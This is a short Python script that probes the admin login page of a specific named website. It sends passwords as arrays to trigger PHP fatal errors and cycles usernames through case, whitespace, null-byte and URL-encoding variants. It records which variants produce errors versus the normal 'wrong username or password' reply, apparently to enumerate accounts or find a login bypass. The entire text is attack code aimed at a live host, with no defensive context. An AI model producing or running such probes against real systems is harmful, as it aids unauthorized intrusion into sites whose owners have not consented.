import requests
B='https://mining.aipopo.click/admin/login.php'
for u in ['ADMIN','Admin','admin ',' admin','admin\t','admin\x00x','admin%00x','adm%69n','admin','nonexistent']:
 r=requests.post(B,data={'username':u,'password[]':'x'},timeout=15)
 fat='Fatal error' in r.text
 print('CASE',repr(u),r.status_code,len(r.content),'FATAL' if fat else ('NORMAL' if '用户名或密码错误' in r.text else r.text[:80].replace('\n',' ')),flush=True)
